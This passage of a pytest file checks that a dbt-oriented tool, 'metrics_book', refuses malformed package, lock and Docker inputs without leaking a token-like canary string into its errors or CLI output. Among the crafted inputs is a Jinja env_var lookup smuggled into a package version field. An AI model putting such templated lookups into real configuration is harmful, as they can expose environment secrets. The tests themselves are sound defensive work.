    from metrics_book.checks.dbt import is_dbt_input
    from metrics_book.checks.syncs import project_of
    from metrics_book.dbt_rules.harness import dev_harness
    from metrics_book.project import ProjectError

    testkit.project(tmp_path / "project", "canary")
    root = tmp_path / "project"
    lock = root / "transform/package-lock.yml"
    lock.unlink()
    if marker == "nested":
        (root / "transform/stack.yml").write_text("# ghp_CANARY\n")
    else:
        (root / "stack.yml").unlink()
        if marker == "dangling":
            (root / "stack.yml").symlink_to("ghp_CANARY")
        else:
            (root / "stack.yml").mkdir()
    assert is_dbt_input(root / "transform/models/probe.sql")
    assert project_of(root / "transform/models/probe.sql") == root
    with pytest.raises((ProjectError, RefusalError)), dev_harness(root / "transform"):
        pytest.fail("Unmanaged deps reached")
    assert not lock.exists()


def test_build_preflight_refuses_project_errors_without_echoing_them(
    tmp_path: Path,
) -> None:
    from metrics_book.dev.process import SubprocessExecutor

    testkit.project(tmp_path / "project", "canary")
    root = tmp_path / "project"
    (root / "transform/packages.yml").write_text(
        "packages:\n- package: dbt-labs/dbt_utils\n"
        "  version: \"{{ env_var('ghp_CANARY') }}\"\n"
    )
    with pytest.raises(RefusalError) as error:
        SubprocessExecutor().run(
            ["docker", "build", "--file", "jobs.Dockerfile", "."], root, {}
        )
    assert "ghp_CANARY" not in str(error.value.refusals)


def test_failed_image_pull_keeps_its_process_exit_reason(tmp_path: Path) -> None:
    from metrics_book.dev import DevError
    from metrics_book.dev.process import SubprocessExecutor

    (tmp_path / "Dockerfile").write_text(
        "FROM localhost:1/ghp_canary/missing:never AS dbt_packages\n# ghp_CANARY\n"
    )
    with pytest.raises(DevError) as error:
        SubprocessExecutor().run(
            ["docker", "build", "--target=dbt_packages", str(tmp_path)], tmp_path, {}
        )
    assert error.value.field == "process.exit_code" and error.value.value == 1
    assert "ghp_CANARY" not in str(error.value)


@pytest.mark.parametrize(
    "name", ["packages.yml", "dependencies.yml", "package-lock.yml"]
)
@pytest.mark.parametrize(
    "content",
    [
        "# ghp_CANARY\npackages: []",
        "packages: [{package: ghp_CANARY, version: 1.0.0}]",
        "packages: [{git: 'https://github.com/ghp_CANARY/x.git', revision: main}]",
        "packages: : [] # ghp_CANARY",
        "packages: *ghp_CANARY",
        "ghp_CANARY: 1\nghp_CANARY: 2",
    ],
    ids=["comment", "name", "url", "syntax", "alias", "duplicate"],
)
def test_mb_check_never_quotes_package_files(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, name: str, content: str
) -> None:
    root = tmp_path / "project"
    testkit.project(root, "canary")
    write_review_owner(root)
    (root / "transform/package-lock.yml").unlink()
    (root / "transform" / name).write_text(content)
    (root / "transform/models/probe.sql").write_text("select 1 as id\n")
    subprocess.run(["git", "add", "--all"], cwd=root, check=True, capture_output=True)
    monkeypatch.chdir(root)
    for options in ([], ["--json"]):
        result = CliRunner().invoke(app, ["check", "--staged", *options])
        safe = all("ghp_CANARY" not in text for text in (result.stdout, result.stderr))
        assert safe and result.exit_code == 1
        assert "sync_definitions" in result.output
    if "*ghp_CANARY" in content or content.count("ghp_CANARY:") == 2:
        from metrics_book.checks.syncs import check_root

        assert check_root(root)


@pytest.mark.parametrize("failure", [False, True])
def test_dbt_deps_results_contain_only_the_exit_code(
    tmp_path: Path, failure: bool
) -> None:
    from metrics_book.dbt_rules.harness import Harness, HarnessError

    (tmp_path / "dbt_project.yml").write_text("name: canary\n")
    (tmp_path / "packages.yml").write_text(
        "packages: [{git: 'file:///ghp_CANARY/missing', revision: main}]"
        if failure
        else "packages: []"
    )
    harness = Harness(tmp_path, tmp_path, {})
    if failure:
        with pytest.raises(HarnessError) as error:
            harness.dbt("deps")
        assert "ghp_CANARY" not in str(error.value)
        assert "exited 2" in str(error.value)
    else:
        result = harness.dbt("deps")
        assert result.stdout == "dbt deps exited 0" and result.stderr == ""


def test_template_lock_previews_only_report_counts() -> None:
    from metrics_book.dbt_packages import package_preview

    raw = b"ghp_CANARY: x\ntemplates:\n  ecommerce:\n    note: ghp_CANARY\n"
    preview = "".join(package_preview(raw, template_lock=True))
    assert "ghp_CANARY" not in preview and "templates: 1" in preview


@pytest.mark.parametrize(
    "name",
    ["packages.yml", "dependencies.yml", "package-lock.yml", "templates.lock.yml"],
)
def test_native_yaml_constructor_errors_are_fixed_refusals(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, name: str
) -> None:
    from metrics_book.checks.syncs import check_root

    root = tmp_path / "project"
    testkit.project(root, "canary")
    path = root / name if name == "templates.lock.yml" else root / "transform" / name
    before = path.read_bytes() if path.exists() else b"templates: {}\n"
    path.write_bytes(before + b"\nx: 2001-13-45 # ghp_CANARY\n")
    monkeypatch.chdir(root)
    if name == "templates.lock.yml":
        result = CliRunner().invoke(
            app, ["templates", "install", "ecommerce", "--dry-run", "--json"]
        )
        assert result.exit_code == 1
        output = result.output
        assert json.loads(result.stdout)["refusals"]
    else:
        findings = check_root(root)
        assert findings
        output = str(findings)
    assert "ghp_CANARY" not in output
